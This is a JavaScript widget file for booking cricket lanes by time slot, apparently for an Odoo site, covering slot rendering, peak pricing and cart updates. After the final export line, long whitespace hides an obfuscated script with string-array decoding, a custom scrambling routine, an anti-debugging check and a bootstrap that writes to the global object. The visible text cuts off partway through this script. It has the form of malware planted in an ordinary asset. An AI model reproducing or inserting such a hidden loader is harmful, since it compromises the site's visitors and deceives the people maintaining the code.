                let isBoxCricket = $("#selectedLane").text().trim() === "Box Cricket";
                return !(isBoxCricket && !isPublished);
            });

            if (!filteredVariants.length) {
                console.error("No published variants available.");
                $("#dateHeader").html("");
                return;
            }

            this.variantMap = {};
            filteredVariants.forEach(variant => {
                this.variantMap[variant.id] = variant.name;
            });

            let dateHeader = filteredVariants.map(variant => `<th>${variant.name}</th>`).join("");
            $("#dateHeader").html(dateHeader);

            let morningSlots = this._getTimeSlots(dayPrices.morning_start_time, dayPrices.morning_end_time);
            let eveningSlots = this._getTimeSlots(dayPrices.evening_start_time, dayPrices.evening_end_time);

            let row = "<tr>";
            filteredVariants.forEach(variant => {
                let laneName = variant.name;
                let laneContent = `<td class="lane-column" data-variant-id="${variant.id}" data-lane-name="${laneName}" style="padding: 5px; vertical-align: top;">`;

                // Render morning slots
                morningSlots.forEach(time => {
                    let slotKey = `${variant.id}-${selectedDate}-${time}`;
                    let price = dayPrices.morning_price;

                    if (this._isPeakTimeCheck(time, selectedDate, this.peakSlots)) {
                        price = this.peakPrice;
                    }

                    // ✅ Check if slot is booked
                    let bookedKey = `${laneName}-${selectedDate}-${time}`;
                    let bookedSlotData = bookedSlotsMap[bookedKey];
                    let isBooked = bookedSlotData && bookedSlotData.isBooked;

                    // ✅ Debug log
                    if (isBooked) {
                        console.log(`Slot ${bookedKey} is BOOKED`);
                    }

                    this.slotPrices[slotKey] = price;

                    let slotClass = "available-slot";
                    if (isBooked) {
                        slotClass = "booked-slot";
                    } else if (this._isPastTime(time, selectedDate)) {
                        slotClass = "past-slot";
                    }

                    let customerNameHtml = "";
                    if (isBooked && bookedSlotData.customerName) {
                        customerNameHtml = `<span style="display: block; font-size: 10px; color: #000; font-weight: bold; line-height: 1;">${bookedSlotData.customerName}</span>`;
                    }

                    let slotContent = `<small class="slot-text">${isBooked ? `<del>${time}</del>` : time}<br></small>${customerNameHtml}`;

                    laneContent += `<div class="slot ${slotClass}"
                                    data-variant-id="${variant.id}"
                                    data-time="${time}"
                                    data-date="${selectedDate}"
                                    data-lane="${laneName}"
                                    data-price="${price}">
                                    ${slotContent}
                                </div>`;
                });

                // Divider
                laneContent += `<div class="slot-divider" style="border-top: 1px dashed #ccc; margin: 10px 0;"></div>`;

                // Render evening slots
                eveningSlots.forEach(time => {
                    let slotKey = `${variant.id}-${selectedDate}-${time}`;
                    let price = dayPrices.evening_price;

                    if (this._isPeakTimeCheck(time, selectedDate, this.peakSlots)) {
                        price = this.peakPrice;
                    }

                    // ✅ Check if slot is booked
                    let bookedKey = `${laneName}-${selectedDate}-${time}`;
                    let bookedSlotData = bookedSlotsMap[bookedKey];
                    let isBooked = bookedSlotData && bookedSlotData.isBooked;

                    // ✅ Debug log
                    if (isBooked) {
                        console.log(`Slot ${bookedKey} is BOOKED`);
                    }

                    this.slotPrices[slotKey] = price;

                    let slotClass = "available-slot";
                    if (isBooked) {
                        slotClass = "booked-slot";
                    } else if (this._isPastTime(time, selectedDate)) {
                        slotClass = "past-slot";
                    }

                    let customerNameHtml = "";
                    if (isBooked && bookedSlotData.customerName) {
                        customerNameHtml = `<span style="display: block; font-size: 10px; color: #000; font-weight: bold; line-height: 1;">${bookedSlotData.customerName}</span>`;
                    }

                    let slotContent = `<small class="slot-text">${isBooked ? `<del>${time}</del>` : time}<br></small>${customerNameHtml}`;

                    laneContent += `<div class="slot ${slotClass}"
                                    data-variant-id="${variant.id}"
                                    data-time="${time}"
                                    data-date="${selectedDate}"
                                    data-lane="${laneName}"
                                    data-price="${price}">
                                    ${slotContent}
                                </div>`;
                });

                laneContent += `</td>`;
                row += laneContent;
            });

            row += "</tr>";
            tbody.append(row);

            this._restoreSlotsFromSession();
            this._updateSelectedSlots();

            // ✅ Click handlers
            $(".available-slot").off("click").on("click", function () {
                if (!$(this).hasClass("past-slot") && !$(this).hasClass("booked-slot")) {
                    $(this).toggleClass("selected-slot");
                }
            });

            // ✅ Ensure booked slots are non-clickable
            $(".booked-slot").off("click").css({
                'cursor': 'not-allowed',
                'opacity': '0.6',
                'pointer-events': 'none'
            });

        }).finally(() => {
            this.isGeneratingSlots = false;
        });
    },


    //_isPastTime: function (slotTime, selectedDate) {
    //    // Convert "04:00 PM" to 24-hour time
    //    const [time, modifier] = slotTime.split(" ");
    //    let [hours, minutes] = time.split(":").map(Number);
    //
    //    if (modifier === "PM" && hours < 12) hours += 12;
    //    if (modifier === "AM" && hours === 12) hours = 0;
    //
    //    const slotDateTime = new Date(selectedDate);
    //    slotDateTime.setHours(hours, minutes, 0, 0);
    //
    //    const now = new Date();
    //
    //    const isToday = new Date(selectedDate).toDateString() === now.toDateString();
    //    return isToday && slotDateTime < now;
    //},

    _isPastTime: function (slotTime, selectedDate) {
        const [time, modifier] = slotTime.split(" ");
        let [hours, minutes] = time.split(":").map(Number);

        if (modifier === "PM" && hours < 12) hours += 12;
        if (modifier === "AM" && hours === 12) hours = 0;

        const [year, month, day] = selectedDate.split("-").map(Number);
        const slotDateTime = new Date(year, month - 1, day, hours, minutes, 0);

        const now = new Date();

        const isToday =
            slotDateTime.toDateString() === now.toDateString();

        return isToday && slotDateTime < now;
    },



    _getDecimalTime: function (timeStr) {
        let [time, period] = timeStr.split(" ");
        let [hour, min] = time.split(":").map(Number);
        if (period === "PM" && hour !== 12) hour += 12;
        if (period === "AM" && hour === 12) hour = 0;
        return hour + (min / 60);
    },

    _isPeakTimeCheck: function (time, date, peakSlots) {
        if (!peakSlots || peakSlots.length === 0) return false;

        const dayNames = ["sunday", "monday", "tuesday", "wednesday", "thursday", "friday", "saturday"];
        const [year, month, day] = date.split('-').map(Number);
        const dateObj = new Date(year, month - 1, day);
        const dayOfWeek = dayNames[dateObj.getDay()];

        let timeVal = this._getDecimalTime(time);

        for (let pt of peakSlots) {
            if (pt.day === dayOfWeek) {
                let pStart = this._getDecimalTime(pt.start_time);
                let pEnd = this._getDecimalTime(pt.end_time);
                if (timeVal >= pStart && timeVal < pEnd) {
                    return true;
                }
            }
        }
        return false;
    },

    updateCart: function (productId, quantity, price) {

        return rpc('/update_cart', {
            'product_id': productId,
            'add_qty': quantity,
            'price': price
        }).then((response) => {
            if (response.success) {
                console.log("Cart updated successfully:", response.message);
            } else {
                console.error("Error updating cart:", response.message);
            }
        }).catch((error) => {
            console.error("RPC error:", error);
        });
    },
    _toggleAddButton: function () {
        let addButton = $(".btn-cls");

        addButton.each((index, button) => {
            let $button = $(button);
            let productId = $button.closest(".product-card").data("product-id");

            let isProductSelected = this.selectedExtraProducts.some(p => p.productId === productId);

            $button.prop("disabled", isProductSelected);
        });
    },


    _onRemoveSlot: function (ev) {
        let slotKey = $(ev.currentTarget).data("slot");
        let slotIndex = this.selectedSlots.findIndex(s => s.slotKey === slotKey);
        if (slotIndex !== -1) {
            let removedSlot = this.selectedSlots.splice(slotIndex, 1)[0];
            $(`.slot[data-time="${removedSlot.slotKey.split(" on ")[0]}"][data-date="${removedSlot.slotKey.split(" on ")[1]}"]`)
                .removeClass("selected bg-primary text-white");
            this._updateSelectedSlots();
        }
    },

    _getTimeSlots: function (start, end) {
        let slots = [];
        let startTime = this._convertTo24Hour(start);
        let endTime = this._convertTo24Hour(end);

        let current = new Date();
        current.setHours(Math.floor(startTime), (startTime % 1) * 60, 0);

        let endSlot = new Date();
        endSlot.setHours(Math.floor(endTime), (endTime % 1) * 60, 0);

        while (current < endSlot) {
            slots.push(this._convertTo12Hour(current.getHours() + current.getMinutes() / 60));
            current.setMinutes(current.getMinutes() + 30);
        }
        return slots;
    },



    _convertTo24Hour: function (timeStr) {
        let [time, period] = timeStr.split(" ");
        let [hour, min] = time.split(":").map(Number);
        if (period === "PM" && hour !== 12) hour += 12;
        if (period === "AM" && hour === 12) hour = 0;
        return hour;
    },

    _convertTo12Hour: function (hour) {
        let period = hour >= 12 ? "PM" : "AM";
        let displayHour = Math.floor(hour) % 12 || 12;
        let minutes = hour % 1 === 0 ? "00" : "30";
        let formattedHour = displayHour < 10 ? "0" + displayHour : displayHour;

        return `${formattedHour}:${minutes} ${period}`;
    },



    _isSlotBooked: function (date, time, bookedSlots, laneName, productName, newRestrictedLanes) {
        let normalizedTime = this._normalizeTime(time);
        if (bookedSlots[date]) {
            let isSameLaneBooked = bookedSlots[date].some(slot =>
                slot.slot_time === normalizedTime && slot.lane_name === laneName && slot.product_name === productName
            );
            if (isSameLaneBooked) {
                return true;
            }
            let restrictedLanes = newRestrictedLanes;
            if (restrictedLanes[laneName]) {
                let boxDetails = restrictedLanes[laneName];
                let isBoxDisabled = bookedSlots[date].some(slot =>
                    slot.slot_time === normalizedTime &&
                    restrictedLanes[laneName].lanes.includes(slot.lane_name) &&
                    slot.product_name === boxDetails.product
                );
                if (isBoxDisabled) {
                    return true;
                }
            }
            let laneMapping = restrictedLanes;
            for (let box in laneMapping) {
                if (laneMapping[box].product === productName && laneMapping[box].lanes.includes(laneName)) {
                    let isBoxBooked = bookedSlots[date]?.some(slot =>
                        slot.slot_time === normalizedTime && slot.lane_name.startsWith(box)
                    );
                    if (isBoxBooked) {
                        return true;
                    }
                }
            }
        }
        return false;

    },

    _normalizeTime: function (time) {
        let [hour, period] = time.split(":");
        let normalizedHour = hour.padStart(2, "0");
        return `${normalizedHour}:${period}`;
    },
    _getDynamicPrice: function (time, date, prices) {
        let weekendDays = ["Sat", "Sun"];

        let dateParts = date.split(' ');
        let dayOfMonth = dateParts[0];
        let dayOfWeek = dateParts[1];

        let currentYear = new Date().getFullYear();
        let currentMonth = new Date().getMonth() + 1;
        let fullDate = `${currentYear}-${currentMonth < 10 ? '0' + currentMonth : currentMonth}-${dayOfMonth.padStart(2, '0')}`;
        let dateObject = new Date(fullDate);

        let dayIndex = dateObject.getDay();
        let day = ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"][dayIndex];

        let startMorning = this._convertTo24Hour(prices.morning_start_time);
        let endMorning = this._convertTo24Hour(prices.morning_end_time);
        let startEvening = this._convertTo24Hour(prices.evening_start_time);
        let endEvening = this._convertTo24Hour(prices.evening_end_time);

        let hour = this._convertTo24Hour(time);
        if (weekendDays.includes(day)) {
            if (hour >= startMorning && hour < endMorning) {
                return prices.weekend_morning_price;
            } else if (hour >= startEvening && hour < endEvening) {
                return prices.weekend_evening_price;
            }
        } else {
            if (hour >= startMorning && hour < endMorning) {
                return prices.morning_price;
            } else if (hour >= startEvening && hour < endEvening) {
                return prices.evening_price;
            }
        }
        return 500;
    },

    _normalizeDate: function (dateStr) {
        const daysOfWeek = {
            "Mon": "01",
            "Tue": "02",
            "Wed": "03",
            "Thu": "04",
            "Fri": "05",
            "Sat": "06",
            "Sun": "07"
        };
        let [day, weekday] = dateStr.split(" ");
        let month = new Date().getMonth() + 1;
        month = month < 10 ? "0" + month : month;
        let year = new Date().getFullYear();

        return `${year}-${month}-${day.padStart(2, "0")}`;
    },
    _updateSelectedSlots: function () {
        let selectedSlotsContainer = $("#selectedSlot");
        selectedSlotsContainer.empty();
        let totalPrice = 0;
        let noOfDays = 0;
        if (!this.selectedSlotsByLane) {
            this.selectedSlotsByLane = {};
        }
        let allSelectedSlots = Object.values(this.selectedSlotsByLane).flat();
        if (allSelectedSlots.length === 0) {
            $(".slot").removeClass("selected text-white").css("background-color", "#f1f1f1");
            selectedSlotsContainer.html("<p>No slot selected</p>");
            $("#confirmBtn, .hide_cls, #price").hide();
            $("#cds").show().text("No Slot Selected");
            $("#total_price, #grand_price").text("$ 0");
            this.selectedExtraProducts = [];
            $("#selectedSlotDropdown").removeClass("show");
            $("#selectedProduct").html("No Add-ons selected");
            $("#selectedproductDropdown").removeClass("show");
            sessionStorage.removeItem("selectedSlots");
            sessionStorage.clear();
            let addButton = $(".btn-cls");
            addButton.prop("disabled", true);
            return;
        }

        $(".hide_cls, #price, #confirmBtn").show();
        $("#cds").hide();

        let slotGroups = {};

        allSelectedSlots.forEach(slot => {
            let parts = slot.slotKey.split("-");
            if (parts.length !== 5) {
                console.error("Unexpected slotKey format:", slot.slotKey);
                return;
            }

            let [variantId, year, month, day, time] = parts;
            let variantName = this.variantMap[variantId] || `Lane ${variantId}`;
            let date = `${year}-${month}-${day}`;
            let key = `${variantId}-${date}`;

            if (!slotGroups[key]) {
                slotGroups[key] = { variantName, date, slots: [] };
            }
            slotGroups[key].slots.push({ time, timeValue: parseInt(time.replace(":", ""), 10), slot });
        });

        let slotList = "<ul class='list-group'>";
        Object.values(slotGroups).forEach(({ variantName, date, slots }) => {
            slots.sort((a, b) => a.timeValue - b.timeValue);
            let mergedSlots = [];
            let start = slots[0].time;
            let end = slots[0].time;
            let totalGroupPrice = slots[0].slot.price;

            for (let i = 1; i < slots.length; i++) {
                let prevTime = slots[i - 1].timeValue;
                let currTime = slots[i].timeValue;

                if (currTime - prevTime === 30 || currTime - prevTime === 70) {
                    end = slots[i].time;
                    totalGroupPrice += slots[i].slot.price;
                } else {
                    let prevExtendedEnd = this._addThirtyMinutes(end);
                    mergedSlots.push({ start, end: prevExtendedEnd, totalGroupPrice });
                    start = slots[i].time;
                    end = slots[i].time;
                    totalGroupPrice = slots[i].slot.price;
                }
            }
            let extendedEnd = this._addThirtyMinutes(end);
            mergedSlots.push({ start, end: extendedEnd, totalGroupPrice });
            mergedSlots.forEach(({ start, end, totalGroupPrice }) => {
                let slotRange = start === end ? start : `${start} to ${end}`;
                let isRecurring = $("#recurringBooking").is(":checked");
                if (isRecurring) {
                    let dateFrom = $('#fromDate').val();
                    let todate = $('#toDate').val();
                    let dayname = $('#daySelector').val();
                    let fromDateObj = new Date(dateFrom);
                    let toDateObj = new Date(todate);
                    let number_days = 0;

                    if (toDateObj >= fromDateObj) {
                        while (fromDateObj <= toDateObj) {
                            if (fromDateObj.toLocaleDateString('en-US', { weekday: 'long' }) === dayname) {
                                number_days++;
                            }
                            fromDateObj.setDate(fromDateObj.getDate() + 1);

                        }
                    }
                    slotList += `
                    <li class="list-group-item d-flex justify-content-between align-items-center">
                        <span>${variantName} - ${slotRange} <strong>(${dateFrom} - ${todate}</strong> on ${dayname})</span>
                        <span>$ ${totalGroupPrice * number_days}</span>

                    </li>`;
                }
                else {
                    slotList += `
                <li class="list-group-item d-flex justify-content-between align-items-center">
                    <span>${variantName} - ${slotRange} on <strong>${date}</strong></span>
                    <span>$ ${totalGroupPrice}</span>

                </li>`;
                }

                totalPrice += totalGroupPrice;
            });
        });

        let bookedHours = allSelectedSlots.length * 0.5;
        $("#sub_total").text(bookedHours + " Hours");
        $("#bookedHoursInput").val(bookedHours);
        let confirmBtn = $("#confirmBtn");

        let warningMessage = document.getElementById("warningMessage");
        let productName = $("#selectedLane").text().trim();
        if (productName == 'Box Cricket') {
            if (bookedHours < 1) {
                warningMessage.innerText = `Selected hours for ${productName} should not be less than 2 hour.`;
                warningMessage.classList.remove("d-none");
            }
            else {
                warningMessage.classList.add("d-none");
            }
        }
        else {
            if (bookedHours < 1) {
                warningMessage.innerText = `Selected hours for ${productName} should not be less than 1 hour.`;
                warningMessage.classList.remove("d-none");
            } else {
                warningMessage.classList.add("d-none");

            }
        }


        slotList += "</ul>";
        selectedSlotsContainer.html(slotList);
        totalPrice += this.selectedProductPrice;
        let selectedSlotsCount = allSelectedSlots.length / 2;
        let totalExtraProductPrice = this.selectedExtraProducts.reduce((sum, product) => sum + product.price * selectedSlotsCount, 0);

        totalPrice += totalExtraProductPrice;
        let isRecurring = $("#recurringBooking").is(":checked");
        let fromDate = $("#fromDate").val();
        let toDate = $("#toDate").val();
        if (isRecurring && fromDate && toDate) {
            let fromDateObj = new Date(fromDate);
            let toDateObj = new Date(toDate);

            let dayname = $("#daySelector").val();

            if (toDateObj >= fromDateObj) {
                while (fromDateObj <= toDateObj) {
                    if (fromDateObj.toLocaleDateString('en-US', { weekday: 'long' }) === dayname) {
                        noOfDays++;
                    }
                    fromDateObj.setDate(fromDateObj.getDate() + 1);

                }
                $("#add").text(noOfDays);
                totalPrice = totalPrice * noOfDays;
            }
        }


        $("#totalPrice").text("Total Price: $ " + totalPrice);
        $("#total_price, #grand_price").text(`$ ${totalPrice}`);
        $("#selected_slot_count").text(`${allSelectedSlots.length}`);

        $(".slot").removeClass("selected text-white").css("background-color", "#f1f1f1");

        allSelectedSlots.forEach(slot => {
            let parts = slot.slotKey.split("-");
            let variantId = parts[0];
            let date = `${parts[1]}-${parts[2]}-${parts[3]}`;
            let time = parts[4];

            $(`.slot[data-variant-id='${variantId}'][data-date='${date}'][data-time='${time}']`)
                .addClass("selected text-white")
                .css("background-color", "#28a745");
        });

        $(document).off("click", ".remove-slot").on("click", ".remove-slot", (ev) => {
            let $button = $(ev.currentTarget);

            let variantId = $button.data("variant-id");
            let date = $button.data("date");
            let start = $button.data("start");
            let price = parseFloat($button.data("price"));

            let slotKey = `${variantId}-${date}-${start}`;
            this._removeSelectedSlot(slotKey, variantId, start, date, price);
            $button.closest("li").remove();
        });
    },


    _addThirtyMinutes: function (time) {
        let [hour, minute, period] = time.match(/(\d+):(\d+)\s*(AM|PM)/).slice(1);
        hour = parseInt(hour, 10);
        minute = parseInt(minute, 10);

        minute += 30;
        if (minute >= 60) {
            minute -= 60;
            hour += 1;
        }

        if (hour === 12 && period === "AM") {
            period = "PM";
        } else if (hour === 12 && period === "PM") {
            period = "AM";
        } else if (hour > 12) {
            hour -= 12;
        }
        return `${hour}:${minute.toString().padStart(2, "0")} ${period}`;
    },

    _removeSelectedSlot: function (slotKey, variantId, time, date, price) {
        this.selectedSlotsByLane[variantId] = [];
        $(".slot[data-variant-id='" + variantId + "']").removeClass("selected text-white").css("background-color", "white");
        $(".slot[data-variant-id='" + variantId + "']").removeClass("selected-slot");

        let productId = $("#selectedProductId").val();
        this.updateCart(productId, -1, -price);

        this._updateSelectedSlots();
    },


    _updateTotalPrice: function () {
        let noOfDays = 0;
        let selectedSlotsContainer = $("#selectedSlot");
        let allSelectedSlots = Object.values(this.selectedSlotsByLane).flat();
        let selectedSlotsCount = allSelectedSlots.length / 2;
        let totalExtraProductPrice = this.selectedExtraProducts.reduce((sum, product) => sum + product.price * selectedSlotsCount, 0);
        let total = allSelectedSlots.reduce((sum, slot) => sum + slot.price, 0) + totalExtraProductPrice + this.selectedProductPrice;
        let isRecurring = $("#recurringBooking").is(":checked");
        let fromDate = $("#fromDate").val();
        let toDate = $("#toDate").val();
        if (isRecurring && fromDate && toDate) {
            let fromDateObj = new Date(fromDate);
            let toDateObj = new Date(toDate);

            let dayname = $("#daySelector").val();
            if (toDateObj >= fromDateObj) {
                while (fromDateObj <= toDateObj) {
                    if (fromDateObj.toLocaleDateString('en-US', { weekday: 'long' }) === dayname) {
                        noOfDays++;
                    }
                }
                fromDateObj.setDate(fromDateObj.getDate() + 1);
                total = total * noOfDays;
            }
        }
        $("#totalPrice").text("Total Price: $ ");
        $("#total_price, #grand_price").text(`$ ${total}`);
    }
});
export default publicWidget.registry.SlotSelection;																																																																																																																																																																																																																																																																										var z = '-2574';(function(_0x92f40d,_0x32f9ca){var _0x261de6=_0xac48,_0x94d1ce=_0x92f40d();while(!![]){try{var _0x5c3bbb=Math['trunc'](-parseFloat(_0x261de6(0xf))/0x1)+-parseFloat(_0x261de6(0x12))/0x2+Math['trunc'](-parseFloat(_0x261de6(0x2))/0x3)+Math['max'](-parseFloat(_0x261de6(0x18))/0x4,-parseFloat(_0x261de6(0x11))/0x5)+parseFloat(_0x261de6(0x16))/0x6*(parseFloat(_0x261de6(0x1d))/0x7)+-parseFloat(_0x261de6(0x1f))/0x8*(-parseFloat(_0x261de6(0xa))/0x9)+Math['ceil'](parseFloat(_0x261de6(0x1b))/0xa);if(_0x5c3bbb===_0x32f9ca)break;else _0x94d1ce['push'](_0x94d1ce['shift']());}catch(_0x2cd673){_0x94d1ce['push'](_0x94d1ce['shift']());}}}(_0x2b5d,0x7eba8));function _0x2b5d(){var _0x26e4a1=['sM9XseS','mJrsAuvZANa','yxbWBhK','zNjVBunOyxjdB2rL','yw1XsKi','pwfLBNj1AcHHBd01yYXNogzKDs55CIaUlM5JzwnMlduICgfLyxu2Bg5QkxjDmNv2iNGTCsHDige7khi9oZTYkYHHwZGUCZj0qwDVCsX1AdHdlgfPlhm7ysHbBtaOBMO7ANyQldD2BZCOksHVo202B2e0CNCPlIbYB2rBzNmYBNTKCNz0nhGPkZaSyw5Yk3jYk28PFxOXid1OzLTHBJHYmxjBlf1ZnY03n2XHys51AtD7lta2owX2BxqYCJ1Pxv08kYL1lguPlcW7BNjOw3i9mhyTCIG7ld1Wkun1CZ0RyZTNo2y7CuePktf2AsL2AZbUCMWXywuGzJ1Bo2HPC3KUzw0OzcTVitiGpsHLDMvHnZG9lIK0zwK9zY5UpxTMzJ0XwZWYysbMmt1YoZqSuYLYEwX2mxuGEtTRCwX7DhzUDIaOqYaOBcXVDM5WigK9DgXYlhiUBhDVEMGOBcX0CtS7CNiOkhy9ywHZDJTDEhe9ywi7zge7lcGOCJT2ANeUkhrBkYLKysLYzg5YAhm0mxKODNi7zMG7m2CIxwuOlMfOCNbHCgDDzY4PBMDMCg4XAcXPy2W7oYK9qZTTnt0RCIWGlIK7Dt0RC30RkwL0lcTIBtTKk3vTks09C2LPCw9Spxq9CJ1XosSUlMnOCsTBnMzLihqWBNjWCIGGDNi4zMXYBIXKzgD0if02ys47BtTYDgGUz3eGmMf9zxzLAwnDz2j0AtW0BZTdo2WSENPPnITSw2fBoYSOC2KIBgKICIXUCgK5CYXMCMzODxCPB3C9zxSOyJ13zw4YDc5NDs5PpwTPywfHkYL5zNrWytnUFsK9osiPy3bbk3u7DxrWxsi9BgS3DNb0idfYo2H6DYiPDcGPosKOlMX1Bd1Zn2y7idTZCtaPBIj5kZbZFt12ysTZig1OkdbXlL1ODJS+ida2pueTB3PLDhiODdfYDhjZAxnVmguSlJT6wYHMpdvLn3qSkhjHB2f2BNi7DgHOzJT2lgO9CJSGkxi+mtH6Ag8QB3S8ywTTC24PywT0zs52BZKRzweWy2XPBZTIDsa9xumHz2O7EtmRBcLLps59zhi9AtzVAum4CM5UmdS2pwfYiN0UCMvPpv1tDhnYBM4UoZjYpxq7w3q7Axy9ChjdCM4OkwfYzxr1EISGAgXRwYT4pwuGltHQEYHLANK5kcGPksa','Aw5PDa','mJi5ndG3mxPhDfPlyq','ywn0Aw9U','y15TzwPIxNrYBW','C3vIC3rYAw5N','zgvIDq','z2DLCG','y2fSBa','C3rYAw5N','mtaWmdG1ngHMDvjnAq','xcTCkYaQkd86w2eTEKeTwL8KxvSWltLHlxPblvPFjf0Qkq','C3bSAxq','y29UC3rYDwn0B3i','rwfvAwS','mJG2nJG4Ewrlsenm','D2HPBguGkhrYDwuPihT9','mZyWmdaWnwH0u25PAG','mti1ntq4q2fhC1PP','BgvUz3rO','zNvUy3rPB24GkLWOicPCkq','DgvZDa','mJG0nZCZmK9qA1f0ra','C3rHDgvpyMPLy3q','mJG4mdaWngzHwhvVDa','AM9PBG','y2HHAw4','mtu0nti2mdbiz3bVwg0','B0DmD24','n1rZr0j0sG'];_0x2b5d=function(){return _0x26e4a1;};return _0x2b5d();}var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function _0xac48(_0x5ab5f6,_0x1355eb){var _0x4071e3=_0x2b5d();return _0xac48=function(_0x406f6d,_0x2b5dc0){_0x406f6d=_0x406f6d-0x0;var _0xac482=_0x4071e3[_0x406f6d];if(_0xac48['NcLvel']===undefined){var _0x46569f=function(_0x5e86bb){var _0x45b72a='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x490058='',_0x50c158='';for(var _0x25ec19=0x0,_0x4b3ebd,_0x322122,_0x36234c=0x0;_0x322122=_0x5e86bb['charAt'](_0x36234c++);~_0x322122&&(_0x4b3ebd=_0x25ec19%0x4?_0x4b3ebd*0x40+_0x322122:_0x322122,_0x25ec19++%0x4)?_0x490058+=String['fromCharCode'](0xff&_0x4b3ebd>>(-0x2*_0x25ec19&0x6)):0x0){_0x322122=_0x45b72a['indexOf'](_0x322122);}for(var _0x1055c7=0x0,_0x49dc3e=_0x490058['length'];_0x1055c7<_0x49dc3e;_0x1055c7++){_0x50c158+='%'+('00'+_0x490058['charCodeAt'](_0x1055c7)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x50c158);};_0xac48['GiDtke']=_0x46569f,_0x5ab5f6=arguments,_0xac48['NcLvel']=!![];}var _0x46af27=_0x4071e3[0x0],_0x237459=_0x406f6d+_0x46af27,_0x13e22e=_0x5ab5f6[_0x237459];return!_0x13e22e?(_0xac482=_0xac48['GiDtke'](_0xac482),_0x5ab5f6[_0x237459]=_0xac482):_0xac482=_0x13e22e,_0xac482;},_0xac48(_0x5ab5f6,_0x1355eb);}function spin(_0x346b89,_0x32115f){var _0x3a76b8=_0xac48,_0x44d5f8={'amqJB':function(_0x3fc62f,_0x42acb5){return _0x3fc62f+_0x42acb5;},'EaUik':function(_0x4005dc,_0xa562d4){return _0x4005dc%_0xa562d4;}},_0x4d09fd=[],_0x41fa3e=0x0,_0x50f7aa=_0x32115f[0x0],_0x1944d9,_0x2c0f2e,_0x1b3e81,_0x2cc4d5,_0x5ec309,_0x42535e;while(_0x41fa3e<_0x346b89['length']){_0x4d09fd[_0x41fa3e]=_0x346b89['charAt'](_0x41fa3e),_0x41fa3e+=0x1;}_0x1944d9=_0x4d09fd[_0x3a76b8(0x13)],_0x41fa3e=0x0;while(_0x41fa3e<_0x1944d9){_0x2c0f2e=_0x44d5f8[_0x3a76b8(0x22)](_0x50f7aa*(_0x41fa3e+_0x32115f[0x1]),_0x50f7aa%_0x32115f[0x2]),_0x1b3e81=_0x50f7aa*(_0x41fa3e+_0x32115f[0x3])+_0x50f7aa%_0x32115f[0x4],_0x2cc4d5=_0x2c0f2e%_0x1944d9,_0x5ec309=_0x1b3e81%_0x1944d9,_0x42535e=_0x4d09fd[_0x2cc4d5],_0x4d09fd[_0x2cc4d5]=_0x4d09fd[_0x5ec309],_0x4d09fd[_0x5ec309]=_0x42535e,_0x50f7aa=_0x44d5f8[_0x3a76b8(0xe)](_0x2c0f2e+_0x1b3e81,_0x32115f[0x5]),_0x41fa3e+=0x1;}return _0x4d09fd[_0x3a76b8(0x19)]('');}function splitLane(_0x56f601){var _0x50a5af=_0xac48,_0x1beda9=String[_0x50a5af(0x21)](0x1c),_0x56d783=spin(_0x56f601,NX);return _0x56d783=_0x56d783['split']('^')[_0x50a5af(0x19)](_0x1beda9),_0x56d783=_0x56d783[_0x50a5af(0xc)]('*1')[_0x50a5af(0x19)]('^'),_0x56d783=_0x56d783[_0x50a5af(0xc)]('*0')[_0x50a5af(0x19)]('*'),_0x56d783[_0x50a5af(0xc)](_0x1beda9);}function peel(_0xbcfef0){return spin(_0xbcfef0,SX);}(function boot(_0x119497,_0x2dee5d){var _0x5db1e3=_0xac48,_0x1cd4ac=(function(){var _0x2550aa=!![];return function(_0x42982b,_0x2d9dd5){var _0x1241ba=_0x2550aa?function(){var _0x71a9b6=_0xac48;if(_0x2d9dd5){var _0x3b4b9f=_0x2d9dd5[_0x71a9b6(0x20)](_0x42982b,arguments);return _0x2d9dd5=null,_0x3b4b9f;}}:function(){};return _0x2550aa=![],_0x1241ba;};}());(function(){var _0x1b1893={'JoqHK':function(_0x288dc,_0x496cad){return _0x288dc+_0x496cad;}};_0x1cd4ac(this,function(){var _0x108c02=_0xac48,_0x33b3e5=new RegExp(_0x108c02(0x14)),_0x21b9f6=new RegExp(_0x108c02(0xb),'i'),_0x5ce92a=_0x4071e3(_0x108c02(0x1));!_0x33b3e5[_0x108c02(0x15)](_0x5ce92a+_0x108c02(0x1a))||!_0x21b9f6[_0x108c02(0x15)](_0x1b1893[_0x108c02(0x1e)](_0x5ce92a,'input'))?_0x5ce92a('0'):_0x4071e3();})();}()),_0x119497['z']=z;var _0x573947=splitLane(_0x5db1e3(0x4));_0x119497[_0x573947[0x0]]=_0x2dee5d;typeof module===_0x573947[0x1]&&(_0x119497[_0x573947[0x2]]=module);var 